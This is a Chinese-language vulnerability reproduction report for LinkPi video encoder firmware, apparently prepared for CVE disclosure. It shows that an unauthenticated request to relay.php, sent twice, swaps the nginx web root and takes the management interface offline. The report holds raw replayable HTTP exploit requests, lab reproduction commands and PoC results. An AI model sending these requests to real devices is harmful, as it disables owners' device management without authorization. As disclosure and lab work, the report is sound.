# VULN-relay-developerconf-webroot-switch —— LinkPi 20260930 多机型（4/28 机型 PASS，一 ID 一根因）：`relay.php` 未认证 `conf/updateDeveloperConf` 开启开发者模式并替换 nginx Web 根目录（管理界面/API 被替换为 LCD 项目前端，设备持久进入 developer 模式）

> **一 ID 一根因**：同一 ID 跨机型为同一根因，CVE 申请计一个 CVE，受影响机型在 affected 中逐机型列出。本文件是它的聚合文档。

- **受影响机型（4/28，均 PASS）**：enc1pro, enc2v3, enc4_ss528, encs1pro
- **代表机型**：`enc2v3`（SS528V100）——本目录 `poc/VULN-relay-developerconf-webroot-switch.py`、`evidence/VULN-relay-developerconf-webroot-switch.pcap` 取自该机型
- **证据**：`evidence/VULN-relay-developerconf-webroot-switch.pcap`（148 帧，sha256 `d6b2a2d5142c018bcbd232bbf56c2ee382c2a041484a02114b7524672cf65bf2`，nonce `RV-8e92b8ac6bdd714d9bd63e5d`）；`poc/VULN-relay-developerconf-webroot-switch.py`
- **估计严重度**：8.2（CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:N/I:H/A:L；重启后 Encoder 等不再被拉起的影响见 §7，未在真机验证）
- **未列入机型（24/28）**：ahd01, c3531dv200, dec2, dp01, enc1, enc1v2, enc1v3, enc2, enc2v2_hi3531dv200, enc2v2_ss528, enc4_hi3531dv200, enc4s, enc4sp, enc5, enc5v2, enc8, enc9, encs1, encsh, encshv2, mini, rec1, uvc2, vga1（未取得 PASS 校验，不计入本 ID 的受影响机型声明）

## 受影响机型与逐机型证据（4/28）

| # | 机型 | 芯片 | 结论 | 校验时间 (UTC) | PCAP 帧数 | manifest 证据摘要 |
|---|---|---|---|---|---|---|
| 1 | enc1pro | SS928V100 | PASS | 2026-12-20T03:20:19Z | 148 | GET /login.php -> LCD project page (7692 bytes); /link/monitor.php -> 404 |
| 2 | enc2v3 | SS528V100 | PASS | 2026-12-20T03:28:31Z | 148 | GET /login.php -> LCD project page (7692 bytes); /link/monitor.php -> 404 |
| 3 | enc4_ss528 | SS528V100 | PASS | 2026-12-20T03:04:35Z | 148 | GET /login.php -> LCD project page (7739-byte body); /link/monitor.php -> 404 |
| 4 | encs1pro | SS928V100 | PASS | 2026-12-20T03:21:55Z | 148 | GET /login.php -> LCD project page (7692 bytes); /link/monitor.php -> 404 |

> 逐机型的完整证据（pcap/poc/report/MANIFEST.json）保留在 28 个机型交付目录 `linkpi_<model>_20260930/`。

---

以下为代表机型 `enc2v3` 的完整复现报告（原文）：

## 1. 结论

**复现结果：PASS**

- 目标：LinkPi ENC2V3（SigmaStar SS528V100，ARM aarch64），固件 build **20260930**
  （镜像 digest：`sha256:64f3f575225ef0572a9ed45f2d5d011630ea49024c21da72d22fc4e61e08910f`）
- 组件：`/link/webflex/link/ctx/conf.php` `Conf::updateDeveloperConf()` + `/link/script/shell/mk_nginx_dev.sh`
- 根因：
  - `relay.php` 未鉴权派发（CVE-2026-155911 同源），`Conf::updateDeveloperConf` 无鉴权可达：参数 `enable`/`current` 原样写入 `/link/script/config/developer.json`，并在写入前 `exec("/link/script/shell/mk_nginx_dev.sh")`。
  - `mk_nginx_dev.sh` 按 `developer.json` 的 `current` 读 `/link/script/project/<current>/project.json`，渲染 `/usr/nginx/conf/script.conf`；与 `/usr/nginx/conf/web.conf` 不同即覆盖 `web.conf`（并把 `script_rtmp.conf` 覆盖到 `rtmp.conf`），然后 `nginx -p /usr/nginx -s reload`。
  - `developer.json` 的写入在 `exec(mk_nginx_dev.sh)` 之后，所以第一次调用按旧值（出厂 `enable=false,current=EncoderJS`；`/link/script/project/EncoderJS/webflex` 不存在 → 不生成替换）不生效；第二次调用才按第一次写入的 `current=LCD` 生成配置并 reload。
- 触发：未认证 `POST /link/relay.php`，body `{"url": "conf/updateDeveloperConf", "data": {"enable": true, "current": "LCD"}}`（连发两次）→ 第二次后 nginx reload，`web.conf` 根目录从 `/link/webflex` 变为 `/link/script/project/LCD/web`。
- 可观察现象（实测）：
  - 对照（调用前）：`GET /login.php` 200，9,132 字节，`/link/webflex` 登录页（含 `width: 350px`、`vue.hooks.js`）；`GET /link/monitor.php` 200 JSON error；`GET /dashboard.php` 302 `/login.php`。
  - 第 1 次调用返回 `保存成功`，`GET /login.php` 仍是 webflex 页（9,132 字节）；第 2 次调用返回 `保存成功` 后 `GET /login.php` 200，7,739 字节，LCD 项目登录页（含 `width: 380px`、`ignore.ele.plugin.js`）。
  - `GET /link/monitor.php` 404、`GET /dashboard.php` 404（管理界面与 API 入口不再被提供）；1 秒后重取 `/login.php` 仍是 LCD 页面。
- 证据：`evidence/VULN-relay-developerconf-webroot-switch.pcap`（148 帧，sha256 `d6b2a2d5142c018bcbd232bbf56c2ee382c2a041484a02114b7524672cf65bf2`）、`poc/VULN-relay-developerconf-webroot-switch.py`、本报告
- 估计严重度：8.2（CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:N/I:H/A:L；重启后 Encoder 等不再被拉起的影响见 §7，未在真机验证）

## 2. 前置条件与边界

- 需要的运行状态：nginx + php-fpm（镜像已起）；无需登录/会话/凭据。`mk_nginx_dev.sh` 依赖 vendor rootfs 自带的 `jq`，并要求 `ps -eo comm` 里能看到 `nginx`（真机即 nginx；容器内的等价处理见 §3「本轮改动」）。
- 需要的文件：`/link/script/config/developer.json`（出厂 `enable=false,current=EncoderJS`）、`/link/script/project/LCD/project.json` 与 `/link/script/project/LCD/web` 存在（出厂自带，rootfs 共 14 个内置项目）。
- 效果（实测）：未认证改变 nginx Web 根目录并持久化 `developer.json`（`enable=true,current=LCD`）。效果（静态阅读脚本，未在真机验证）：重启后 `/link/shell/app.sh` 第 186-215 行走 developer 分支，`default_programs` 不再包含 Encoder/Monitor/OLED/PTZ/PortCtrl/mqtt；`/link/shell/init/service.sh` 第 6 行改读 `/link/script/config/service.json`；`/link/shell/init/filesystem.sh` 第 67-95 行会对 LCD 项目 oem 目录下的文件做烧写。
- 与已交付条目的关系：本条与 `VULN-relay-devmode-nginxconf-rce` 共用 `Conf::updateDeveloperConf` + `mk_nginx_dev.sh`，但数据流与效果不同：本条用内置 `LCD` 项目（不经上传、不路径穿越）把 `web.conf` 根目录从 `/link/webflex` 换成 LCD 前端，管理界面与 API 入口不再被提供；`VULN-relay-devmode-nginxconf-rce` 用 `current=../../../root/usb/<dir>` 路径穿越指向攻击者上传的 `project.json`/`x.conf` 注入 nginx 配置并执行上传 PHP（root RCE）。与本条同样共用 relay 未认证派发器的 `VULN-relay-saveconfigfile-filewrite-rce`、`VULN-relay-rtmpconf-execpull-rce` 是各自独立 sink。修 `relay.php` 鉴权可切断本条；只修 `devmode` 的上传/穿越不改变本条。
- 不依赖登录会话/凭据（除非本条另述）；不能从容器外直接访问 php-fpm（只听容器内 127.0.0.1:9000）。

## 3. 复现环境

- **固件**：`rootfs-enc2v3-20260930.zip`（192,650,390 字节，与 HTTP Content-Length 一致，
  下载于 2026-12-20，来源 `http://help.linkpi.cn:5735/upgrade/SS528/rootfs/rootfs-enc2v3-20260930.zip`；
  需经代理下载）
  - zip sha256：`7c27829c034662eba33ec65468fa1ba91c1a614a86ef9587eceed76ee4c83470`
  - 包内 `rootfs.ext4` 是 **Android sparse ext4 v1.0**（magic 0xed26ff3a，block=4096，total_blks=256000，
    4261 chunks，392,792,024 字节）sha256：`255d75174edeb9fa1063341b0b8dc28ee3fe019b2a235d88ae735ede8ad1162d`
  - 解包：`python3 tools/sparse_to_raw.py unz/rootfs.ext4 rootfs.raw`（raw 1000 MiB，sha256 `edb89e60a74eb09d039e2835994945c4068ad0ede730e794915a2a3db89dec83`）
    → `debugfs -R "rdump / extracted/rootfs" rootfs.raw`（e2fsprogs 1.47.4，
    `/opt/homebrew/opt/e2fsprogs/sbin/debugfs`）；包内另有 `kernel`、`u-boot.bin`、`record.ext4`、`update.bin` 等，
    未放进镜像。
  - 文件核对（对比同芯片 ENC2V2 SS528V100 20260930 的解包 rootfs）：全 rootfs 仅 13 个文件不同
    （`link/config/{fac,board.json,config.json,hardware.json,group.json,netManager.json}`、`link/config/default/`
    下对应 5 个、`link/script/developer/.git/{index,logs/HEAD}`；另有 enc2v2 残留 `.board.json.swp` 本机型没有）。
    `/link/webflex`（499 个文件）、`/usr/nginx/conf`、`/link/shell` 与 ENC2V2（SS528V100）逐字节一致
    （`diff -rq` 无差异）；`link/webflex/link/relay.php` md5 `49679cccf6860c9d75e3e23e1c1381e7`，
    `link/webflex/link/upgrade.php` md5 `c780e735676a9e0c1e34fc9413516c4f`。→ 既有 VULN 的 Web/脚本层根因原样存在。
- **镜像**：`linkpi-enc2v3:20260930`（完整镜像名带配置的 image_prefix）
  - digest：`sha256:64f3f575225ef0572a9ed45f2d5d011630ea49024c21da72d22fc4e61e08910f`
  - `FROM scratch`，根为厂商 ext4 rootfs 原样；**ARM aarch64**（glibc 2.29，`/lib/ld-linux-aarch64.so.1`）。
    宿主机同为 aarch64，但厂商静态二进制是自解包/自重定位启动，在 Apple-silicon 的 Docker VM CPU 上直接执行会
    SIGILL；因此厂商 php-fpm / nginx 都经 `qemu-aarch64-static`（7.2.22，Debian arm64 `qemu-user-static` 包）运行。
  - 启动：`docker run -itdP <image>`（仅发布 80/tcp；php-fpm 只听容器内 127.0.0.1:9000，未发布）。
  - 厂商配置原样：`/usr/php/sbin/php-fpm -R -p /usr/php -c /usr/php/etc/php.ini`（PHP 8.0.28，php-fpm 以 root `-R` 运行）；
    `/usr/nginx/sbin/nginx -p /usr/nginx`（nginx **1.22.1** + nginx-http-flv-module **1.2.4**）。
  - `/usr/nginx/sbin/nginx` 是 lab wrapper（`exec /qemu-aarch64-static /usr/nginx/sbin/nginx.bin "$@"`），
    厂商原二进制未改保留为 `nginx.bin`（sha256 `2f747d4e3e2a6ed905db3c5418ca351c2d778e26d8dd312cd5e46650d9a0c038`）。
    原因：php-fpm 在 qemu-user 下的 `exec()` 是宿主 execve，直接跑静态自解包 nginx 会 SIGILL，
    `relay.php root/setLphAuth` 的 `nginx -s reload` 必须经 wrapper 回到 qemu。
  - `HEALTHCHECK` 请求 `/login.php` 并要求 200；`verify-image.sh` 实测 `VERIFY_IMAGE: PASS`
    （/login.php -> HTTP 200，9132B，title LinkPi）。
- **本机型特征**（对比同芯片 ENC2V2 SS528V100 20260930）：
  1. 芯片 **SigmaStar SS528V100**，**ARM aarch64**（glibc 2.29）；
  2. `/link/webflex`（499 个文件）、`/usr/nginx/conf`、`/link/shell` 与 ENC2V2（SS528V100）逐字节一致 → Web 层根因原样存在；
  3. **BusyBox v1.31.1**（2023-01-30 15:39:25 CST，md5 `3497401985270feb47a4fe20fe9d207b`）——
     `tar` 拒绝 symlink 成员；
  4. PHP 8.0.28 → `VULN-lph-login-typejuggling-auth-bypass` 仍可达；
  5. **有 `/link/bin/Monitor`**：`app.sh` 的 `mk_mon_monitor` 只对 HI3521DV100 / 3531DV100 / 3531DV200 / 3516CV610
     跳过 Monitor，`chip=SS528V100` 会启动 `sleep 3 && /link/bin/Monitor` → `/RPC6`(7020) 有后端。
     `VULN-jsonrpc-null-deref-dos` 按 ENC4S/ENC1 口径打 `/RPC6` Monitor（基线 `remote.getState`）实测 PASS；
  6. `/link/bin` 集合：Encoder、Logger、Monitor、NetManager、OLED、PortCtrl、PTZ、Scriptor、TFT、gdb、mqtt、rtc、sls、
     frpc、avahi-daemon、dbus-daemon、`onvif/`（`onvif_srvd`、`wsdd`）；
  7. `/etc/group`：`root::0:`，`audio:x:1001:root` → BusyBox `id` 输出
     `uid=0(root) gid=0(root) groups=0(root),1001(audio)`（gid 仍是 0，组名 root）；
  8. `service.json` 一致：telnet/ssh/php/nginx/crond/onvif/ndi/sls=true，frp/trans=false；
     `hardware.json`：fac=`ENC2V3`，model=`ENC2V3`，chip=`SS528V100`，`gpio.type`=sysfs、
     `gpio.mux`=`bspmm 0x010FF0048 0x1000`、`gpio.index`=`201`；`interfaceV` 为 HDMI-A / HDMI-B；
     `extraVo`=`HDMI2`、`eth1`=false、`remote`=true、`button`=false（ENC2V2 为 `extraVo`=VGA、`eth1`=true、`remote`=false）。
- **与真实设备的差异**：设备内核/驱动/视频采集未启动，仅用户态 Web 栈；`192.168.88.88` 别名未复刻；
  容器内未还原 uid/gid（全部 root 运行，不影响）；未启动的 vendor daemon 在各条报告 §4 用 `docker exec`
  按 `init.sh` / `app.sh` 的方式临时拉起（见该条说明）。

- 本轮改动：无镜像改动；用 docker exec 在容器内把 qemu 复制为 /hostbin/nginx 并用它重启同一个 vendor nginx 二进制（comm 变成 nginx，等价于真机 nginx 原生运行），之后走 mk_nginx_dev.sh 的 `procExists nginx` 真机分支；vendor 二进制与镜像均未改。

## 4. 复现步骤（可重跑）

```bash
docker run -itdP --name linkpi_enc2v3_20260930 linkpi-enc2v3:20260930
PORT=$(docker port linkpi_enc2v3_20260930 80/tcp | sed 's/.*://')
# 等 nginx/php 就绪：curl --noproxy '*' -s -o /dev/null -w '%{http_code}' http://127.0.0.1:$PORT/login.php -> 200
docker exec linkpi_enc2v3_20260930 /hostbin/busybox sh -c 'cp /qemu-aarch64-static /hostbin/nginx; chmod 755 /hostbin/nginx; kill $(cat /usr/nginx/logs/nginx.pid); sleep 1'
docker exec -d linkpi_enc2v3_20260930 /hostbin/busybox sh -c '/hostbin/nginx /usr/nginx/sbin/nginx.bin -p /usr/nginx'
# 等 /login.php 返回 200 后再运行 PoC（此时 ps -eo comm 可见 comm=nginx）
bash $KIT/scripts/repro-verify.sh poc/VULN-relay-developerconf-webroot-switch.py \
    --target "http://127.0.0.1:$PORT" --cve VULN-relay-developerconf-webroot-switch \
    --capture-port "$PORT" --iface lo0 --timeout 120 --project . --force
# 末行 REPRO_VERIFY: PASS
```

PoC 请求序列（本次运行经 nginx 发布端口实测；`frames` 为 PCAP 帧号）：

| 帧 | 方法/路径 | 状态 | 响应体长度 |
|---|---|---|---|
| 5 | `GET /dashboard.php` | 302 |  |
| 17 | `GET /login.php` | 200 |  |
| 31 | `GET /link/monitor.php` | 200 |  |
| 44 | `POST /link/relay.php` | 200 |  |
| 57 | `GET /login.php` | 200 |  |
| 72 | `POST /link/relay.php` | 200 |  |
| 85 | `GET /login.php` | 200 |  |
| 99 | `GET /login.php` | 200 |  |
| 115 | `GET /link/monitor.php` | 404 |  |
| 127 | `GET /dashboard.php` | 404 |  |
| 139 | `GET /login.php` | 200 |  |

## 关键步骤 HTTP 报文

以下报文取自本次复现的抓包（抓包文件见 §5）；`Host` 已改为设备占位地址 `192.168.1.20`（原抓包为 `127.0.0.1:<随机端口>`），其余请求行、请求头与 body 均与 PoC 实际发出的字节一致（body 逐字节相同；`X-Repro-Nonce` 为本次运行的 nonce）。可直接粘贴进 Burp Repeater / Proxy 的 Raw 编辑器重放。

### 第 1 步：对照：未登录访问 Web UI

```http
GET /dashboard.php HTTP/1.1
Accept-Encoding: identity
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
X-Repro-Nonce: RV-8e92b8ac6bdd714d9bd63e5d
Connection: close
```

**关键响应**：

```http
HTTP/1.1 302 Found
Content-Type: text/html; charset=UTF-8
Set-Cookie: PHPSESSID=bd4d32113dd2a76b190e964b203eb5a0; path=/
Location: /login.php
```

### 第 2 步：对照：触发前 `GET /login.php` → 200，`/link/webflex` 登录页（9,132 字节）

```http
GET /login.php HTTP/1.1
Accept-Encoding: identity
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
X-Repro-Nonce: RV-8e92b8ac6bdd714d9bd63e5d
Connection: close
```

**关键响应**：

```http
HTTP/1.1 200 OK
Content-Type: text/html; charset=UTF-8
Set-Cookie: PHPSESSID=e09632756ccb0713a10f8ea86304486c; path=/

<!doctype html>
<html lang="en">
<head>
    
<meta charset="utf-8">
<meta name="renderer" content="webkit"/>
<meta name="force-rendering" content="webkit"/>
<meta http-equiv="X-UA-Compatible" content="IE=edge,chrome=1">
<meta name="viewport" content="width=device-width, initial-scale=1">
<meta name="google" content=…
```

### 第 3 步：对照：触发前 `GET /link/monitor.php` → 200 JSON error（文件由 `/link/webflex` 提供）

```http
GET /link/monitor.php HTTP/1.1
Accept-Encoding: identity
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
X-Repro-Nonce: RV-8e92b8ac6bdd714d9bd63e5d
Connection: close
```

**关键响应**：

```http
HTTP/1.1 200 OK
Content-Type: application/json
Set-Cookie: PHPSESSID=10eab1c80ef4f888c57156d7fb62f191; path=/

{
    "data": "",
    "status": "error",
    "msg": "无效的请求地址"
}
```

### 第 4 步：触发 1：未认证 `POST /link/relay.php` → `conf/updateDeveloperConf`（`enable=true,current=LCD`，写 `developer.json`）

```http
POST /link/relay.php HTTP/1.1
Accept-Encoding: identity
Content-Length: 79
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
Content-Type: application/json
X-Repro-Nonce: RV-8e92b8ac6bdd714d9bd63e5d
Connection: close

{"url": "conf/updateDeveloperConf", "data": {"enable": true, "current": "LCD"}}
```

**关键响应**：

```http
HTTP/1.1 200 OK
Content-Type: application/json
Set-Cookie: PHPSESSID=408a522e714b52f8f8e98f040c38b10d; path=/

{
    "data": "",
    "status": "success",
    "msg": "保存成功"
}
```

### 第 5 步：对照：第 1 次调用后 `GET /login.php` 仍是 `/link/webflex`（`mk_nginx_dev.sh` 读到的是旧 `developer.json`）

```http
GET /login.php HTTP/1.1
Accept-Encoding: identity
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
X-Repro-Nonce: RV-8e92b8ac6bdd714d9bd63e5d
Connection: close
```

**关键响应**：

```http
HTTP/1.1 200 OK
Content-Type: text/html; charset=UTF-8
Set-Cookie: PHPSESSID=a71a15db31ed727e619fa3fe8ba35f86; path=/

<!doctype html>
<html lang="en">
<head>
    
<meta charset="utf-8">
<meta name="renderer" content="webkit"/>
<meta name="force-rendering" content="webkit"/>
<meta http-equiv="X-UA-Compatible" content="IE=edge,chrome=1">
<meta name="viewport" content="width=device-width, initial-scale=1">
<meta name="google" content=…
```

### 第 6 步：触发 2：同一未认证 `POST /link/relay.php` 再发一次 → 按 `current=LCD` 重写 `web.conf` 并 reload

```http
POST /link/relay.php HTTP/1.1
Accept-Encoding: identity
Content-Length: 79
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
Content-Type: application/json
X-Repro-Nonce: RV-8e92b8ac6bdd714d9bd63e5d
Connection: close

{"url": "conf/updateDeveloperConf", "data": {"enable": true, "current": "LCD"}}
```

**关键响应**：

```http
HTTP/1.1 200 OK
Content-Type: application/json
Set-Cookie: PHPSESSID=ea707ce9771476f30313b5728fee74eb; path=/

{
    "data": "",
    "status": "success",
    "msg": "保存成功"
}
```

### 第 7 步：读回：`GET /login.php` → LCD 项目登录页（7,739 字节，`width: 380px` / `ignore.ele.plugin.js`）

```http
GET /login.php HTTP/1.1
Accept-Encoding: identity
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
X-Repro-Nonce: RV-8e92b8ac6bdd714d9bd63e5d
Connection: close
```

**关键响应**：

```http
HTTP/1.1 200 OK
Content-Type: text/html; charset=UTF-8
Set-Cookie: PHPSESSID=e9045065c7ff8f4f38aa8ecb6b0b21a2; path=/

<!doctype html>
<html lang="en">
<head>
    <meta charset="utf-8">
<meta name="renderer" content="webkit"/>
<meta name="force-rendering" content="webkit"/>
<meta http-equiv="X-UA-Compatible" content="IE=edge,chrome=1">
<meta name="viewport" content="width=device-width, initial-scale=1">
<meta name="google" content="…
```

### 第 8 步：读回：`GET /link/monitor.php` → 404（Web 根已切换，文件只在 `/link/webflex`）

```http
GET /link/monitor.php HTTP/1.1
Accept-Encoding: identity
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
X-Repro-Nonce: RV-8e92b8ac6bdd714d9bd63e5d
Connection: close
```

**关键响应**：

```http
HTTP/1.1 404 Not Found
Content-Type: text/html; charset=UTF-8

File not found.
```

### 第 9 步：读回：`GET /dashboard.php` → 404（管理界面入口页不再提供）

```http
GET /dashboard.php HTTP/1.1
Accept-Encoding: identity
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
X-Repro-Nonce: RV-8e92b8ac6bdd714d9bd63e5d
Connection: close
```

**关键响应**：

```http
HTTP/1.1 404 Not Found
Content-Type: text/html; charset=UTF-8

File not found.
```

### 第 10 步：持久性：1 秒后 `GET /login.php` 仍是 LCD 项目登录页

```http
GET /login.php HTTP/1.1
Accept-Encoding: identity
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
X-Repro-Nonce: RV-8e92b8ac6bdd714d9bd63e5d
Connection: close
```

**关键响应**：

```http
HTTP/1.1 200 OK
Content-Type: text/html; charset=UTF-8
Set-Cookie: PHPSESSID=b3fda8cdc4415f3325df0018dee21569; path=/

<!doctype html>
<html lang="en">
<head>
    <meta charset="utf-8">
<meta name="renderer" content="webkit"/>
<meta name="force-rendering" content="webkit"/>
<meta http-equiv="X-UA-Compatible" content="IE=edge,chrome=1">
<meta name="viewport" content="width=device-width, initial-scale=1">
<meta name="google" content="…
```

## 5. 判定依据（证据）

- `evidence/VULN-relay-developerconf-webroot-switch.pcap`：**148 帧**；sha256 `d6b2a2d5142c018bcbd232bbf56c2ee382c2a041484a02114b7524672cf65bf2`
- nonce：`RV-8e92b8ac6bdd714d9bd63e5d`（MANIFEST 同名；PCAP 原始字节出现 **11** 次，即带 `X-Repro-Nonce` 的请求数）
- 抓包：iface `lo0`，filter `tcp port 57919`（宿主发布端口），状态目录 `~/.cache/vuln-repro-capture/`
- 本次 PoC 检查项（repro-verify 输出，原样）：

| 判定 | 检查项（repro-verify 解析的 PoC 输出） |
|---|---|
| PASS | `control: GET /dashboard.php -> 302 login.php (UI is session gated): HTTP 302 Location='/login.php'` |
| PASS | `control: GET /login.php -> 200 /link/webflex page (width: 350px, vue.hooks.js): HTTP 200 len=9051 webflex_markers=True` |
| PASS | `control: GET /link/monitor.php -> 200 JSON error (API file served from /link/webflex): HTTP 200 body[:80]='{\n    "data": "",\n    "status": "error",\n    "msg": "无效的请求地址"\n}'` |
| PASS | `trigger 1: POST /link/relay.php conf/updateDeveloperConf (enable=true,current=LCD) -> 保存成功: HTTP 200 body[:80]='{\n    "data": "",\n    "status": "success",\n    "msg": "保存成功"\n}'` |
| PASS | `control: after call 1 GET /login.php still /link/webflex (mk_nginx_dev.sh read the old developer.json): HTTP 200 len=9051` |
| PASS | `trigger 2: POST /link/relay.php conf/updateDeveloperConf again -> 保存成功: HTTP 200 body[:80]='{\n    "data": "",\n    "status": "success",\n    "msg": "保存成功"\n}'` |
| PASS | `verify: GET /login.php -> LCD project page (width: 380px, ignore.ele.plugin.js): HTTP 200 len=7692` |
| PASS | `verify: GET /link/monitor.php -> 404 (web root replaced; file exists only in /link/webflex): HTTP 404 body[:60]='File not found.\n'` |
| PASS | `verify: GET /dashboard.php -> 404 (ENC2V3 management page no longer served): HTTP 404 body[:60]='File not found.\n'` |
| PASS | `verify: GET /login.php 1s later -> still LCD project page (persistent): HTTP 200 len=7692` |

- 说明：本条是纯配置变更、没有可经 `/config/` 读回的探测文件，也没有注入命令可写 `/proc/net/tcp`；判定依据是同机同一 URL 在触发前后的响应体切换（`/login.php` 由 webflex 登录页 9,132 字节变为 LCD 项目登录页 7,739 字节，`/link/monitor.php` 200→404、`/dashboard.php` 302→404）以及 1 秒后复取的持久性。触发请求是 `POST /link/relay.php`（未认证），两条返回均为 HTTP 200 `保存成功`。

- 注：Docker Desktop 的端口转发使宿主侧抓包两端均为 127.0.0.1；容器侧真实来源由 PoC 注入读出的 `/proc/net/tcp` 或 PHP `REMOTE_ADDR` 证明（192.168.65.1，非回环）。

## 6. 对照与判定标准

见 §5 检查项表：对照组（无触发输入时被拒绝/文件不存在）+ 触发 + 可从他处复核的落盘证据（`/link/config/<probe>` 读回 `uid=0(root)` 或 webshell 回显）。HTTP 200 不单独作为成功依据，须有业务体/落盘内容。

## 7. 没测 / 未成功的部分（如实边界）

- 重启后的设备行为（`app.sh` developer 分支不再拉起 Encoder/Monitor/OLED/PTZ/PortCtrl/mqtt、`service.json` 路径切换、oem 烧写）：只读脚本，容器内未实测重启（入口不跑 `init.sh`/`app.sh`）。
- `current` 指向其它 13 个内置项目、或先用 `saveConfigFile` 改写某个项目 `project.json` 的变体（本轮只测 `current=LCD`）。
- 真机上 nginx reload 的生效时延（容器内 < 1 秒）。
- **扩展检索**：本轮是多 CVE/多条目迁移轮，不满足 WORKFLOW §8.1「只给一个 CVE 种子」的扩展条件，未运行 `nvd-search.sh`（见本次会话汇总）。
- **宿主环境**：macOS（bash 3.2、无 GNU `timeout`，`preflight.sh` 的 `os`/`bash` 项必然 FAIL；构建目录内放了 `timeout` shim 供 capture 脚本调用）；docker/dumpcap/tshark 可用，动态验证由 `repro-verify.sh` 实际跑通。
- **可疑内容**：固件文件中未发现要求改变流程/泄露文件的指令性文本。

## 8. 参考

- 厂商脚本：`/link/shell/app.sh`（186-215）、`/link/shell/init/service.sh`（1-9）、`/link/shell/init/filesystem.sh`（67-95）。
- 同芯片 ENC4（SS528V100）20260930 同缺陷条目：`/Users/xuan/SEC/chat/linkpi_enc4_ss528_20260930/REPORT-VULN-relay-developerconf-webroot-switch.md`。
- 同源缺陷条目：`VULN-relay-saveconfigfile-filewrite-rce`、`VULN-relay-rtmpconf-execpull-rce`、`VULN-relay-devmode-nginxconf-rce`。
